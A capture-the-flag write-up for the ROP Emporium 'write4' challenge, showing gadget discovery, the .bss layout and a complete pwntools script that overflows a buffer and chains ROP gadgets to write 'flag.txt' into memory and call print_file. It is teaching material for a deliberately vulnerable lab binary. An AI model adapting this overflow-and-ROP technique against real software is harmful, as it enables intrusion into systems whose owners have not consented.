# Writeup for write4

## Goal
Construct a ROP chain that writes the string `flag.txt` into memory and calls
`print_file` with that pointer so the binary prints the flag.

## Useful tools
- **readelf** for locating the `.bss` segment.
- **sunacchi** for gadget finding (and tools such as ROPgadget or Ropper can do
  the same work).
- **iaito** to disassemble `libwrite4.so` and inspect function prologues.
- **pwntools** to script the payload creation.

## About BSS
The BSS (Block Started by Symbol) segment contains uninitialized globals and
statics. The loader zeroes it before execution, so the space already holds null
bytes that act as terminators.

We can find the segment with `readelf`:

```sh
$ readelf -S write4 | grep -E "bss|Name"
  [Nr] Name              Type             Address           Offset
  [24] .bss              NOBITS           0000000000601038  00001038
```

## Useful gadgets
With the `usefulGadgets` label we found:

```asm
Gadget 45
Address             Instruction
------------------  -----------
0x0000000000400628  mov qword ptr [r14], r15
0x000000000040062b  ret
```

It stores the 8 bytes from `r15` into the address pointed at by `r14`, which
lets us write `flag.txt`.

The following gadget lets us set up both registers before committing the write:

```asm
Gadget 55
Address             Instruction
------------------  -----------
0x000000000040068c  pop r12
0x000000000040068e  pop r13
0x0000000000400690  pop r14
0x0000000000400692  pop r15
0x0000000000400694  ret
```

Inspecting `libwrite4.so` with `iaito` reveals the beginning of `print_file`:

```asm
140: print_file (char *arg1);
`- args(rdi) vars(3:sp[0x10..0x40])
0x00000943      push     rbp
0x00000944      mov      rbp,    rsp
0x00000947      sub      rsp,    0x40
0x0000094b      mov      qword [filename],  rdi             ; arg1
0x0000094f      mov      qword [stream],  0
0x00000957      mov      rax,    qword [filename]
0x0000095b      lea      rsi,    [0x00000a37]               ; const char *mode ; "r"
0x00000962      mov      rdi,    rax                        ; const char *filename
0x00000965      call     fopen 
```

We just need to deliver the address of our string in `rdi`, and gadget 62 provides that:

```asm
Gadget 62
Address             Instruction
------------------  -----------
0x0000000000400693  pop rdi
0x0000000000400694  ret
```

**Question:** We can only write 8 bytes; how do we add the terminating `\0` to `"flag.txt"`?

**Answer:** The BSS is zeroed, so the byte immediately following the eight
written characters is already `\0`.

## Exploit script instruction
With these pieces in place the script is simple:

```py
import pwn
import sys
import struct

_ = sys.stdout.buffer.write(
    # --- Stage 0: Overflow the buffer ---
    b"A" * 40

    # --- Stage 1: Load "flag.txt" into .bss and write it ---
    + pwn.p64(0x40068b)                         # pop rbp; pop r12; pop r13; pop r14; pop r15; ret
    + pwn.p64(0x0)                              # rbp
    + pwn.p64(0x0)                              # r12
    + pwn.p64(0x0)                              # r13
    + pwn.p64(0x0000000000601040)               # r14 -> destination in .bss
    + struct.pack(">Q", 0x666C61672E747874)     # r15 -> "flag.txt"
    + pwn.p64(0x400628)                         # mov qword ptr [r14], r15; ret

    # --- Stage 2: Call print_file with the written address ---
    + pwn.p64(0x0000000000400693)               # pop rdi
    + pwn.p64(0x0000000000601040)               # pointer to "flag.txt"
    + pwn.p64(0x00400510)                       # print_file
)
```

## Result

```sh
$ python3 write4_exploit.py | ./write4
write4 by ROP Emporium
x86_64

Go ahead and give me the input already!

> Thank you!
ROPE{a_placeholder_32byte_flag!}
Segmentation fault         python3 write4_exploit.py | ./write4
```
